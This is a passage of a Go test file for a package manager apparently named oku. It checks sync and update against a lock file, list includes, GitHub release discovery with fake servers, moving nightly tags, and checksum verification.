		t.Fatalf("sync: %v\n%s", err, out)
	}

	out, err = m.run(t, "", "list")
	must(t, err)

	if !strings.Contains(out, "keep") || strings.Contains(out, "drop") {
		t.Fatalf("list after sync:\n%s", out)
	}

	if !strings.Contains(out, "1.2.3") || strings.Contains(out, "2.0.0") {
		t.Fatalf("sync did not use the locked version:\n%s", out)
	}

	if !exists(m.profile("bin", "tool")) || exists(m.profile("bin", "drop")) {
		t.Fatal("profile bin does not match the list")
	}

	locked, err := os.ReadFile(filepath.Join(m.config, "oku.lock"))
	must(t, err)

	if strings.Contains(string(locked), "'drop'") {
		t.Fatalf("oku.lock still pins drop:\n%s", locked)
	}

	out, err = m.run(t, "", "update")
	must(t, err)

	if !strings.Contains(out, "1.2.3 -> 2.0.0") {
		t.Fatalf("update did not move tool to 2.0.0:\n%s", out)
	}
}

func TestB13SyncStopsOnChangedManifestUntilUpdate(t *testing.T) {
	m := newMachine(t)
	ref := m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`)

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	body, err := os.ReadFile(ref)
	must(t, err)
	must(t, os.WriteFile(ref, append(body, []byte("\n# changed upstream\n")...), 0o644))

	_, err = m.run(t, "", "sync")
	if err == nil || !strings.Contains(err.Error(), "oku update tool") {
		t.Fatalf("want sync to stop and name oku update, got %v", err)
	}

	if _, err := m.run(t, "", "update", "tool"); err != nil {
		t.Fatalf("update: %v", err)
	}

	if out, err := m.run(t, "", "sync"); err != nil {
		t.Fatalf("sync after update: %v\n%s", err, out)
	}
}

func TestB15SyncAppendsMissingPlatformAndKeepsOthers(t *testing.T) {
	m := newMachine(t)
	ref := m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`)

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	lockPath := filepath.Join(m.config, "oku.lock")
	host := platform.Host().String()

	locked, err := os.ReadFile(lockPath)
	must(t, err)

	// The lock now looks as if another machine wrote it.
	foreign := strings.ReplaceAll(string(locked), host, "plan9-mips")
	must(t, os.WriteFile(lockPath, []byte(foreign), 0o644))

	if out, err := m.run(t, "", "sync"); err != nil {
		t.Fatalf("sync: %v\n%s", err, out)
	}

	locked, err = os.ReadFile(lockPath)
	must(t, err)

	for _, want := range []string{"platform.plan9-mips]", "platform." + host + "]"} {
		if !strings.Contains(string(locked), want) {
			t.Fatalf("oku.lock lacks %s:\n%s", want, locked)
		}
	}

	section := func(text, name string) string {
		_, after, _ := strings.Cut(text, "platform."+name+"]")
		before, _, _ := strings.Cut(after, "[")

		return before
	}

	if section(foreign, "plan9-mips") != section(string(locked), "plan9-mips") {
		t.Fatalf("sync rewrote the plan9-mips entry:\n%s", locked)
	}
}

// namedManifest writes a manifest for package name into file, shipping one
// executable called bin.
func (m machine) namedManifest(t *testing.T, file, name, bin string) string {
	t.Helper()

	archive, sum := m.archive(t, file, map[string]string{bin: script})
	path := filepath.Join(m.fixtures, file+".toml")

	must(t, os.WriteFile(path, []byte(fmt.Sprintf(
		"[package]\nname = %q\n[version]\nvalue = \"1.2.3\"\n"+
			"[[artifact]]\nurl = \"file://%s\"\nsha256 = %q\nbin = [%q]\n",
		name, archive, sum, bin,
	)), 0o644))

	return path
}

func TestB16IncludeMergesListsAndLocalEntryWins(t *testing.T) {
	m := newMachine(t)
	m.namedManifest(t, "extra", "extra", "extra")
	m.namedManifest(t, "shared-base", "shared", "shared-base")
	local := m.namedManifest(t, "shared-local", "shared", "shared-local")

	base := filepath.Join(m.fixtures, "base.toml")
	must(t, os.WriteFile(base, []byte(
		"[packages]\nextra = \"./extra.toml\"\nshared = \"./shared-base.toml\"\n",
	), 0o644))

	must(t, os.MkdirAll(m.config, 0o755))
	must(t, os.WriteFile(filepath.Join(m.config, "oku.toml"), []byte(fmt.Sprintf(
		"include = [%q]\n\n[packages]\nshared = %q\n", base, local,
	)), 0o644))

	if out, err := m.run(t, "", "sync"); err != nil {
		t.Fatalf("sync: %v\n%s", err, out)
	}

	if !exists(m.profile("bin", "extra")) || !exists(m.profile("bin", "shared-local")) ||
		exists(m.profile("bin", "shared-base")) {
		t.Fatal("profile does not hold extra plus the local shared")
	}

	locked, err := os.ReadFile(filepath.Join(m.config, "oku.lock"))
	must(t, err)

	if !strings.Contains(string(locked), "[[include]]") || !strings.Contains(string(locked), base) {
		t.Fatalf("oku.lock does not pin the include:\n%s", locked)
	}

	_, err = m.run(t, "", "remove", "extra")
	if err == nil || !strings.Contains(err.Error(), "include") {
		t.Fatalf("want remove to refuse an included package, got %v", err)
	}

	// A list on this machine is the user's own file, so sync reads it as it is.
	must(t, os.WriteFile(base, []byte("[packages]\nshared = \"./shared-base.toml\"\n"), 0o644))

	if out, err := m.run(t, "", "sync"); err != nil {
		t.Fatalf("sync after an edit of a local include: %v\n%s", err, out)
	}

	if exists(m.profile("bin", "extra")) {
		t.Fatal("extra left the include but stayed in the profile")
	}
}

func TestB16SyncStopsWhenAListFromAURLChanged(t *testing.T) {
	m := newMachine(t)

	server := httptest.NewServer(http.FileServer(http.Dir(m.fixtures)))
	t.Cleanup(server.Close)

	m.namedManifest(t, "extra", "extra", "extra")
	m.namedManifest(t, "other", "other", "other")

	base := filepath.Join(m.fixtures, "base.toml")
	must(
		t,
		os.WriteFile(base, []byte("[packages]\nextra = \""+server.URL+"/extra.toml\"\n"), 0o644),
	)

	must(t, os.MkdirAll(m.config, 0o755))
	must(t, os.WriteFile(filepath.Join(m.config, "oku.toml"),
		[]byte("include = [\""+server.URL+"/base.toml\"]\n"), 0o644))

	if out, err := m.run(t, "", "sync"); err != nil {
		t.Fatalf("sync: %v\n%s", err, out)
	}

	must(
		t,
		os.WriteFile(base, []byte("[packages]\nother = \""+server.URL+"/other.toml\"\n"), 0o644),
	)

	_, err := m.run(t, "", "sync")
	if err == nil || !strings.Contains(err.Error(), "oku update") {
		t.Fatalf("want sync to stop on a changed list from a URL, got %v", err)
	}

	if !exists(m.profile("bin", "extra")) || exists(m.profile("bin", "other")) {
		t.Fatal("the refused sync changed the profile")
	}

	// The list changed, so update takes it only with the user's yes.
	if out, err := m.run(t, "", "update", "--yes"); err != nil {
		t.Fatalf("update: %v\n%s", err, out)
	}

	if exists(m.profile("bin", "extra")) || !exists(m.profile("bin", "other")) {
		t.Fatal("update did not accept the changed list")
	}
}

func TestB17WhenSkipsOtherPlatformsAndKeepsTheirLockEntry(t *testing.T) {
	m := newMachine(t)
	here := m.namedManifest(t, "here", "here", "here")
	elsewhere := m.namedManifest(t, "elsewhere", "elsewhere", "elsewhere")

	must(t, os.MkdirAll(m.config, 0o755))
	must(t, os.WriteFile(filepath.Join(m.config, "oku.toml"), []byte(fmt.Sprintf(
		"[packages]\nhere = { ref = %q, when = { os = %q } }\n"+
			"elsewhere = { ref = %q, when = { os = \"plan9\" } }\n",
		here, platform.Host().OS, elsewhere,
	)), 0o644))

	lockPath := filepath.Join(m.config, "oku.lock")
	must(t, os.WriteFile(lockPath, []byte(fmt.Sprintf(
		"[[package]]\nname = 'elsewhere'\nref = '%s'\nmanifest_sha256 = 'abc'\nversion = '1.2.3'\n"+
			"[package.platform.plan9-mips]\nstrategy = 'artifact'\nurl = 'file:///x'\nsha256 = 'def'\n",
		elsewhere,
	)), 0o644))

	if out, err := m.run(t, "", "sync"); err != nil {
		t.Fatalf("sync: %v\n%s", err, out)
	}

	if !exists(m.profile("bin", "here")) || exists(m.profile("bin", "elsewhere")) {
		t.Fatal("profile does not hold exactly the matching package")
	}

	locked, err := os.ReadFile(lockPath)
	must(t, err)

	for _, want := range []string{"'elsewhere'", "plan9-mips", "sha256 = 'def'", "'here'"} {
		if !strings.Contains(string(locked), want) {
			t.Fatalf("oku.lock lacks %s:\n%s", want, locked)
		}
	}
}

func TestB18SyncRefAdoptsListAndLockWithIdenticalStoreHashes(t *testing.T) {
	const commit = "3333333333333333333333333333333333333333"

	files := map[string][]byte{}

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/api/repos/me/machines/commits/HEAD" {
			_, _ = w.Write([]byte(commit))

			return
		}

		body, ok := files[r.URL.Path]
		if !ok {
			http.NotFound(w, r)

			return
		}

		_, _ = w.Write(body)
	}))
	defer server.Close()

	setUp := func() machine {
		m := newMachine(t)
		m.opts.GitHubAPI = server.URL + "/api"
		m.opts.GitHubRaw = server.URL + "/raw"

		return m
	}

	// The publisher installs a package, then publishes its list and lock.
	publisher := setUp()

	manifest, err := os.ReadFile(publisher.namedManifest(t, "tool", "tool", "tool"))
	must(t, err)

	files["/plain/tool.toml"] = manifest

	_, err = publisher.run(t, "", "add", server.URL+"/plain/tool.toml")
	must(t, err)

	for _, name := range []string{"oku.toml", "oku.lock"} {
		body, err := os.ReadFile(filepath.Join(publisher.config, name))
		must(t, err)

		files["/raw/me/machines/"+commit+"/"+name] = body
	}

	want := publisher.storeEntries(t)

	for range 2 {
		m := setUp()

		out, err := m.run(t, "", "sync", "github:me/machines")
		if err != nil {
			t.Fatalf("sync github:me/machines: %v\n%s", err, out)
		}

		if !strings.Contains(out, "1 locked package") {
			t.Fatalf("sync did not adopt the lock:\n%s", out)
		}

		if got := m.storeEntries(t); !slices.Equal(got, want) {
			t.Fatalf("store holds %v, the publisher has %v", got, want)
		}

		if !exists(m.profile("bin", "tool")) {
			t.Fatal("tool is not in the profile")
		}

		_, err = m.run(t, "", "sync", "github:me/machines")
		if err == nil || !strings.Contains(err.Error(), "already holds a list") {
			t.Fatalf("want a second adoption to be refused, got %v", err)
		}
	}

	// A list with no packages still holds what the user wrote, and one with an
	// empty [packages] holds nothing.
	for _, tc := range []struct {
		list    string
		refused bool
	}{
		{"[vars]\nemail = \"me@example.com\"\n", true},
		{"[packages]\n", false},
	} {
		m := setUp()
		m.writeFilesList(t, tc.list)

		_, err := m.run(t, "", "sync", "github:me/machines")
		if refused := err != nil && strings.Contains(err.Error(), "already holds a list"); refused != tc.refused {
			t.Fatalf("with %q, want a refusal %v, got %v", tc.list, tc.refused, err)
		}

		if body, _ := os.ReadFile(filepath.Join(m.config, "oku.toml")); tc.refused && string(body) != tc.list {
			t.Fatalf("a refused adoption changed the list:\n%s", body)
		}
	}
}

func TestB19RelativeRefsStartAtTheListAndRemoteListsRejectAbsolutePaths(t *testing.T) {
	const commit = "4444444444444444444444444444444444444444"

	m := newMachine(t)
	m.namedManifest(t, "tool", "tool", "tool")

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/api/repos/me/lists/commits/HEAD":
			_, _ = w.Write([]byte(commit))
		case "/raw/me/lists/" + commit + "/oku.toml":
			_, _ = w.Write([]byte("[packages]\ntool = \"/etc/tool.toml\"\n"))
		default:
			http.NotFound(w, r)
		}
	}))
	defer server.Close()

	m.opts.GitHubAPI = server.URL + "/api"
	m.opts.GitHubRaw = server.URL + "/raw"

	listPath := filepath.Join(m.config, "oku.toml")
	must(t, os.MkdirAll(m.config, 0o755))

	// The list is in the config directory and the test runs elsewhere, so
	// "../../fixtures" only resolves when it starts at the list.
	must(
		t,
		os.WriteFile(listPath, []byte("[packages]\ntool = \"../../fixtures/tool.toml\"\n"), 0o644),
	)

	if out, err := m.run(t, "", "sync"); err != nil {
		t.Fatalf("sync with a relative ref: %v\n%s", err, out)
	}

	// A colon in a file name is no scheme, so the path still starts at the list.
	data, err := os.ReadFile(filepath.Join(m.fixtures, "tool.toml"))
	must(t, err)
	must(t, os.WriteFile(filepath.Join(m.fixtures, "my:tool.toml"), data, 0o644))
	must(t, os.WriteFile(listPath, []byte("[packages]\ntool = \"../../fixtures/my:tool.toml\"\n"), 0o644))

	if out, err := m.run(t, "", "sync"); err != nil {
		t.Fatalf("sync with a relative ref whose name holds a colon: %v\n%s", err, out)
	}

	must(t, os.WriteFile(listPath, []byte("include = [\"github:me/lists\"]\n"), 0o644))

	_, err = m.run(t, "", "sync")
	if err == nil || !strings.Contains(err.Error(), "local path") {
		t.Fatalf("want a remote list naming a local path to fail, got %v", err)
	}
}

func TestB19AddStoresAFileInsideTheProjectRelativeToIt(t *testing.T) {
	m := newMachine(t)

	manifest, err := os.ReadFile(m.namedManifest(t, "tool", "tool", "tool"))
	must(t, err)

	project := filepath.Join(m.fixtures, "work", "api")
	must(t, os.MkdirAll(filepath.Join(project, "recipes"), 0o755))
	must(t, os.WriteFile(filepath.Join(project, "oku.toml"), nil, 0o644))
	must(t, os.WriteFile(filepath.Join(project, "recipes", "tool.toml"), manifest, 0o644))

	m.opts.WorkDir = project

	_, err = m.run(t, "", "add", filepath.Join(project, "recipes", "tool.toml"))
	must(t, err)

	for _, name := range []string{"oku.toml", "oku.lock"} {
		data, err := os.ReadFile(filepath.Join(project, name))
		must(t, err)

		if !strings.Contains(string(data), "./recipes/tool.toml") ||
			strings.Contains(string(data), project) {
			t.Fatalf("%s does not hold the ref relative to the project:\n%s", name, data)
		}
	}

	// The hook compares the lock with the copy in the profile.
	_, err = m.run(t, "", "allow")
	must(t, err)

	t.Setenv("PATH", "/usr/bin:/bin")

	if out := m.apply(
		t,
	); !strings.Contains(
		os.Getenv("PATH"),
		filepath.Dir(m.projectBin(t, "tool")),
	) {
		t.Fatalf("the hook did not apply the project right after add:\n%s", out)
	}

	// Another checkout is the same project at another path.
	moved := filepath.Join(m.fixtures, "elsewhere")
	must(t, os.Rename(project, moved))
	must(t, removeAll(m.data))

	locked, err := os.ReadFile(filepath.Join(moved, "oku.lock"))
	must(t, err)

	m.opts.WorkDir = moved

	out, err := m.run(t, "", "sync")
	if err != nil || !strings.Contains(out, "profile now holds 1 package") {
		t.Fatalf("sync in the moved project: %v\n%s", err, out)
	}

	after, err := os.ReadFile(filepath.Join(moved, "oku.lock"))
	must(t, err)

	if string(after) != string(locked) {
		t.Fatalf("sync in the moved project changed the lock:\n%s", after)
	}
}

// releaseServer fakes the GitHub releases API for owner/tool. The test changes
// tags between calls, and hits counts the requests. Like GitHub it sends an
// ETag and answers 304 to a request whose If-None-Match holds it, and
// unchanged counts those answers. Like GitHub its Link header names the next
// and the last page, and nextOnly leaves out the last.
type releaseServer struct {
	*httptest.Server

	tags      []string
	hits      int
	unchanged int
	nextOnly  bool
	// sizes are the page sizes the requests asked for, in order.
	sizes []int
	// latest is the tag of the release the server marks as latest.
	latest string
	// prereleases are tags whose names read as releases but that the server
	// marks as prereleases.
	prereleases []string

	// together holds each request for a page after the first until that many
	// have been in flight at once, for up to a second. most records the most
	// requests for later pages that were in flight at once.
	together, inFlight, most int
	mu                       sync.Mutex
}

func newReleaseServer(t *testing.T, tags ...string) *releaseServer {
	t.Helper()

	rs := &releaseServer{tags: tags}
	rs.Server = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/api/repos/owner/tool/releases/latest" && rs.latest != "" {
			_, _ = fmt.Fprintf(w, `{"tag_name": %q}`, rs.latest)

			return
		}

		if r.URL.Path != "/api/repos/owner/tool/releases" {
			http.NotFound(w, r)

			return
		}

		rs.mu.Lock()
		rs.hits++
		rs.mu.Unlock()

		// The server gives one page of the tags, the way GitHub does.
		tags := rs.tags

		if size, err := strconv.Atoi(r.URL.Query().Get("per_page")); err == nil {
			rs.mu.Lock()
			rs.sizes = append(rs.sizes, size)
			rs.mu.Unlock()

			page := max(1, atoi(r.URL.Query().Get("page")))
			from := min((page-1)*size, len(tags))
			tags = tags[from:min(from+size, len(tags))]

			if page > 1 {
				rs.arrive()
			}

			if from+size < len(rs.tags) {
				link := fmt.Sprintf(`<%s%s?per_page=%d&page=%d>; rel="next"`, rs.URL, r.URL.Path, size, page+1)
				if !rs.nextOnly {
					link += fmt.Sprintf(
						`, <%s%s?per_page=%d&page=%d>; rel="last"`,
						rs.URL, r.URL.Path, size, (len(rs.tags)+size-1)/size,
					)
				}

				w.Header().Set("Link", link)
			}
		}

		var items []string

		for _, tag := range tags {
			items = append(items, fmt.Sprintf(
				`{"tag_name": %q, "draft": %t, "prerelease": %t}`,
				tag, strings.HasSuffix(tag, "-draft"),
				strings.Contains(tag, "-rc") || slices.Contains(rs.prereleases, tag),
			))
		}

		body := "[" + strings.Join(items, ",") + "]"
		sum := sha256.Sum256([]byte(body))
		etag := `"` + hex.EncodeToString(sum[:8]) + `"`

		w.Header().Set("ETag", etag)

		if r.Header.Get("If-None-Match") == etag {
			rs.mu.Lock()
			rs.unchanged++
			rs.mu.Unlock()

			w.WriteHeader(http.StatusNotModified)

			return
		}

		_, _ = w.Write([]byte(body))
	}))
	t.Cleanup(rs.Close)

	return rs
}

// arrive counts a request for a later page in flight and waits until together
// of them have been in flight at once.
func (rs *releaseServer) arrive() {
	rs.mu.Lock()
	rs.inFlight++
	rs.most = max(rs.most, rs.inFlight)
	rs.mu.Unlock()

	for deadline := time.Now().Add(time.Second); time.Now().Before(deadline); {
		rs.mu.Lock()
		enough := rs.most >= rs.together
		rs.mu.Unlock()

		if enough {
			break
		}

		time.Sleep(5 * time.Millisecond)
	}

	rs.mu.Lock()
	rs.inFlight--
	rs.mu.Unlock()
}

func atoi(s string) int {
	n, _ := strconv.Atoi(s)

	return n
}

// discoveredManifest writes a manifest whose versions come from the release
// server, plus one archive per version.
func (m machine) discoveredManifest(t *testing.T, versions ...string) string {
	t.Helper()

	for _, version := range versions {
		m.archive(
			t,
			"tool-v"+version,
			map[string]string{"tool": "#!/bin/sh\necho " + version + "\n"},
		)
	}

	path := filepath.Join(m.fixtures, "tool.toml")
	must(t, os.WriteFile(path, []byte(fmt.Sprintf(
		"[package]\nname = \"tool\"\n"+
			"[version]\nfrom = \"github-releases\"\nrepo = \"owner/tool\"\nstrip_prefix = \"v\"\n"+
			"[[artifact]]\nurl = \"file://%s/tool-{{tag}}.tar.gz\"\nbin = [\"tool\"]\n",
		m.fixtures,
	)), 0o644))

	return path
}

func (m machine) toolOutput(t *testing.T) string {
	t.Helper()

	out, err := exec.Command(m.profile("bin", "tool")).Output()
	must(t, err)

	return strings.TrimSpace(string(out))
}

func TestB118AddFindsAVersionPastTheFirstPageOfReleases(t *testing.T) {
	m := newMachine(t)

	// GitHub gives 100 releases to a page, so 2.0.3 is on the third.
	var tags []string
	for i := 250; i > 0; i-- {
		tags = append(tags, fmt.Sprintf("v2.0.%d", i))
	}

	server := newReleaseServer(t, tags...)
	m.opts.GitHubAPI = server.URL + "/api"

	ref := m.discoveredManifest(t, "2.0.3")

	_, err := m.run(t, "", "add", ref+"@2.0.3")
	must(t, err)

	if got := m.toolOutput(t); got != "2.0.3" {
		t.Fatalf("add installed %s, want 2.0.3 from the third page", got)
	}
}

func TestB455LatestTakesTheReleaseTheForgeMarksAsLatest(t *testing.T) {
	m := newMachine(t)

	// An older stream left a higher version behind, as Throne's 4.3.7.
	server := newReleaseServer(t, "v4.3.7", "v1.3.1", "v1.3.0")
	server.latest = "v1.3.1"
	m.opts.GitHubAPI = server.URL + "/api"

	ref := m.discoveredManifest(t, "4.3.7", "1.3.1", "1.3.0")
	data, err := os.ReadFile(ref)
	must(t, err)
	must(t, os.WriteFile(ref, []byte(strings.Replace(string(data), "strip_prefix = \"v\"\n",
		"strip_prefix = \"v\"\nlatest = true\n", 1)), 0o644))

	if out, err := m.run(t, "", "add", ref); err != nil || m.toolOutput(t) != "1.3.1" {
		t.Fatalf("add did not take the latest release 1.3.1: %v\n%s", err, out)
	}

	// A pinned version and a range pick from every release.
	if out, err := m.run(t, "", "add", ref+"@4.3.7"); err != nil || m.toolOutput(t) != "4.3.7" {
		t.Fatalf("a pin did not reach 4.3.7: %v\n%s", err, out)
	}

	_, err = m.run(t, "", "remove", "tool")
	must(t, err)

	if out, err := m.run(t, "", "add", ref+"@>=4"); err != nil || m.toolOutput(t) != "4.3.7" {
		t.Fatalf("a range did not reach 4.3.7: %v\n%s", err, out)
	}
}

func TestB456LatestNeedsAReleaseSource(t *testing.T) {
	m := newMachine(t)
	path := filepath.Join(m.fixtures, "tool.toml")
	must(t, os.WriteFile(path, []byte("[package]\nname = \"tool\"\n[version]\nfrom = \"git-tags\"\n"+
		"repo = \"https://example.com/tool.git\"\nlatest = true\n"+
		"[[artifact]]\nurl = \"https://example.com/tool.tar.gz\"\nbin = [\"tool\"]\n"), 0o644))

	out, err := m.run(t, "", "manifest", "lint", path)
	if err == nil || !strings.Contains(out, "version.latest needs version.from") {
		t.Fatalf("lint does not refuse latest with git-tags: %v\n%s", err, out)
	}
}

func TestB200AddFindsAVersionPastTheFirstHundredReleases(t *testing.T) {
	m := newMachine(t)

	// A nightly stream on top hides the stable stream past the first 100.
	var tags []string
	for i := 120; i > 0; i-- {
		tags = append(tags, fmt.Sprintf("nightly-%d", i))
	}

	tags = append(tags, "v2.0.1", "v1.0.0")

	server := newReleaseServer(t, tags...)
	m.opts.GitHubAPI = server.URL + "/api"

	ref := m.discoveredManifest(t, "2.0.1", "1.0.0")

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	if got := m.toolOutput(t); got != "2.0.1" {
		t.Fatalf("add installed %s, want 2.0.1 from past the first 100 releases", got)
	}
}

func TestB250UpdateAsksGitHubWhetherReleasesChangedAndUsesTheAnswerItHas(t *testing.T) {
	m := newMachine(t)
	server := newReleaseServer(t, "v1.0.0")
	m.opts.GitHubAPI = server.URL + "/api"

	ref := m.discoveredManifest(t, "1.0.0", "1.1.0")

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	// Nothing changed, so GitHub answers 304 and oku uses the list it kept.
	_, err = m.run(t, "", "update")
	must(t, err)

	if server.unchanged == 0 {
		t.Fatal("update asked for the whole release list again")
	}

	if got := m.toolOutput(t); got != "1.0.0" {
		t.Fatalf("update after a 304 installed %s, want 1.0.0", got)
	}

	// A new release changes the answer, and update takes it.
	server.tags = []string{"v1.1.0", "v1.0.0"}

	_, err = m.run(t, "", "update")
	must(t, err)

	if got := m.toolOutput(t); got != "1.1.0" {
		t.Fatalf("update installed %s, want the new release 1.1.0", got)
	}
}

func TestB251AddSaysHowLongToWaitWhenGitHubAsksOkuToSlowDown(t *testing.T) {
	m := newMachine(t)

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Retry-After", "42")
		w.WriteHeader(http.StatusTooManyRequests)
	}))
	t.Cleanup(server.Close)

	m.opts.GitHubAPI = server.URL + "/api"

	_, err := m.run(t, "", "add", m.discoveredManifest(t, "1.0.0"))
	if err == nil || !strings.Contains(err.Error(), "try again in 42 seconds") {
		t.Fatalf("want an error that says to wait 42 seconds, got %v", err)
	}
}

func TestB254WithoutGITHUB_TOKENOkuAsksGhForItsLogin(t *testing.T) {
	m := newMachine(t)

	// A gh on PATH that is logged in to github.com only.
	bin := filepath.Join(m.fixtures, "gh-bin")
	must(t, os.MkdirAll(bin, 0o755))
	must(t, os.WriteFile(filepath.Join(bin, "gh"), []byte(
		"#!/bin/sh\n[ \"$*\" = \"auth token --hostname github.com\" ] && echo from-gh\n",
	), 0o755))
	t.Setenv("PATH", bin+string(os.PathListSeparator)+os.Getenv("PATH"))

	var seen []string

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		seen = append(seen, r.Header.Get("Authorization"))
		_, _ = w.Write([]byte(`[{"tag_name": "v1.0.0"}]`))
	}))
	t.Cleanup(server.Close)

	m.opts.GitHubAPI = server.URL + "/api"

	_, err := m.run(t, "", "add", m.discoveredManifest(t, "1.0.0"))
	must(t, err)

	if len(seen) == 0 || seen[0] != "Bearer from-gh" {
		t.Fatalf("GitHub got %q, want the token of gh", seen)
	}
}

func TestB20AddPicksNewestDiscoveredVersionOrThePinnedOne(t *testing.T) {
	m := newMachine(t)
	// The forge marks v1.11.0 a prerelease, though its name reads as a release.
	// stable is no version, and its name does not mark a prerelease.
	server := newReleaseServer(
		t, "stable", "v1.2.0", "v1.10.0", "v1.11.0", "v2.0.0-rc1", "v3.0.0-draft", "nightly",
	)
	server.prereleases = []string{"v1.11.0"}
	m.opts.GitHubAPI = server.URL + "/api"

	ref := m.discoveredManifest(t, "1.2.0", "1.10.0", "1.11.0")

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	if got := m.toolOutput(t); got != "1.10.0" {
		t.Fatalf("add installed %s, want the newest release 1.10.0", got)
	}

	_, err = m.run(t, "", "add", ref+"@1.2.0")
	must(t, err)

	if got := m.toolOutput(t); got != "1.2.0" {
		t.Fatalf("add @1.2.0 installed %s", got)
	}

	_, err = m.run(t, "", "add", ref+"@9.9.9")
	if err == nil || !strings.Contains(err.Error(), "1.10.0") {
		t.Fatalf("want an unknown version to fail and name the newest, got %v", err)
	}
}

func TestB21VersionsOnlyMoveOnUpdate(t *testing.T) {
	m := newMachine(t)
	server := newReleaseServer(t, "v1.0.0")
	m.opts.GitHubAPI = server.URL + "/api"

	ref := m.discoveredManifest(t, "1.0.0", "1.1.0")

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	server.tags = append(server.tags, "v1.1.0")
	server.hits = 0

	must(t, removeAll(m.data))

	_, err = m.run(t, "", "sync")
	must(t, err)

	if got := m.toolOutput(t); got != "1.0.0" {
		t.Fatalf("sync moved tool to %s", got)
	}

	if server.hits != 0 {
		t.Fatalf("sync listed releases %d times, want the locked version used as is", server.hits)
	}

	out, err := m.run(t, "", "update")
	must(t, err)

	if got := m.toolOutput(t); got != "1.1.0" || !strings.Contains(out, "1.0.0 -> 1.1.0") {
		t.Fatalf("update left tool at %s:\n%s", got, out)
	}

	_, err = m.run(t, "", "add", ref+"@1.0.0")
	must(t, err)

	_, err = m.run(t, "", "update")
	must(t, err)

	if got := m.toolOutput(t); got != "1.0.0" {
		t.Fatalf("update moved a package pinned to 1.0.0 to %s", got)
	}
}

// nightlyServer fakes GitHub for owner/tool's moving tag "nightly" and serves
// its one asset. publish moves the tag, and hits counts the API requests.
type nightlyServer struct {
	*httptest.Server

	commit string
	body   []byte
	// digest is what the API reports for the asset.
	digest string
	hits   int
}

func newNightlyServer(t *testing.T) *nightlyServer {
	t.Helper()

	ns := &nightlyServer{}
	ns.Server = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/api/repos/owner/tool/releases/tags/nightly":
			ns.hits++

			fmt.Fprintf(
				w,
				`{"tag_name": "nightly", "draft": false, "prerelease": true, "published_at": "2026-01-01T00:00:00Z",`+
					`"assets": [{"name": "tool.tar.gz", "browser_download_url": %q, "digest": "sha256:%s"}]}`,
				ns.URL+"/dl/tool.tar.gz", ns.digest,
			)
		case "/api/repos/owner/tool/commits/nightly":
			ns.hits++

			fmt.Fprintf(
				w,
				`{"sha": %q, "commit": {"committer": {"date": "2026-09-20T05:23:16Z"}}}`,
				ns.commit,
			)
		case "/dl/tool.tar.gz":
			_, _ = w.Write(ns.body)
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(ns.Close)

	return ns
}

// publish moves the tag to commit with a tool that prints say.
func (ns *nightlyServer) publish(t *testing.T, m machine, commit, say string) {
	t.Helper()

	path, sum := m.archive(t, "nightly", map[string]string{"tool": "#!/bin/sh\necho " + say + "\n"})

	body, err := os.ReadFile(path)
	must(t, err)

	ns.commit, ns.body, ns.digest = commit, body, sum
}

// manifest writes a manifest that follows the tag and states no checksum.
func (ns *nightlyServer) manifest(t *testing.T, m machine) string {
	t.Helper()

	path := filepath.Join(m.fixtures, "tool.toml")
	must(t, os.WriteFile(path, []byte(fmt.Sprintf(
		"[package]\nname = \"tool\"\n"+
			"[version]\nfrom = \"github-releases\"\nrepo = \"owner/tool\"\ntag = \"nightly\"\n"+
			"[[artifact]]\nurl = \"%s/dl/tool.tar.gz\"\nbin = [\"tool\"]\n",
		ns.URL,
	)), 0o644))

	return path
}

const (
	nightlyCommitA = "aaaaaaa111111111111111111111111111111111"
	nightlyCommitB = "bbbbbbb222222222222222222222222222222222"
)

func TestB106AMovingTagInstallsUpdatesAndRollsBack(t *testing.T) {
	m := newMachine(t)
	server := newNightlyServer(t)
	m.opts.GitHubAPI = server.URL + "/api"
	server.publish(t, m, nightlyCommitA, "monday")

	_, err := m.run(t, "", "add", server.manifest(t, m))
	must(t, err)

	out, err := m.run(t, "", "list")
	must(t, err)

	if got := m.toolOutput(t); got != "monday" || !strings.Contains(out, "2026.09.20-aaaaaaa") {
		t.Fatalf("add installed %s:\n%s", got, out)
	}

	out, err = m.run(t, "", "update")
	must(t, err)

	if strings.HasPrefix(out, "tool ") || strings.Contains(out, "\ntool ") {
		t.Fatalf("update changed a tag that did not move:\n%s", out)
	}

	server.publish(t, m, nightlyCommitB, "tuesday")

	out, err = m.run(t, "", "update")
	must(t, err)

	if got := m.toolOutput(t); got != "tuesday" ||
		!strings.Contains(out, "2026.09.20-aaaaaaa -> 2026.09.20-bbbbbbb") {
		t.Fatalf("update left tool at %s:\n%s", got, out)
	}

	server.body = nil

	_, err = m.run(t, "", "rollback")
	must(t, err)

	if got := m.toolOutput(t); got != "monday" {
		t.Fatalf("rollback left tool at %s", got)
	}
}

func TestB107AMovingTagDownloadMustMatchTheAPIDigest(t *testing.T) {
	m := newMachine(t)
	server := newNightlyServer(t)
	m.opts.GitHubAPI = server.URL + "/api"
	server.publish(t, m, nightlyCommitA, "monday")
	server.digest = strings.Repeat("0", 64)

	_, err := m.run(t, "", "add", server.manifest(t, m))
	if err == nil || !strings.Contains(err.Error(), "checksum mismatch") {
		t.Fatalf("add should refuse a download that does not match the API digest, got %v", err)
	}

	if entries := m.storeEntries(t); len(entries) != 0 {
		t.Fatalf("the rejected download left %v in the store", entries)
	}

	if _, err := os.Lstat(m.profile("bin", "tool")); err == nil {
		t.Fatal("the rejected download reached the profile")
	}
}

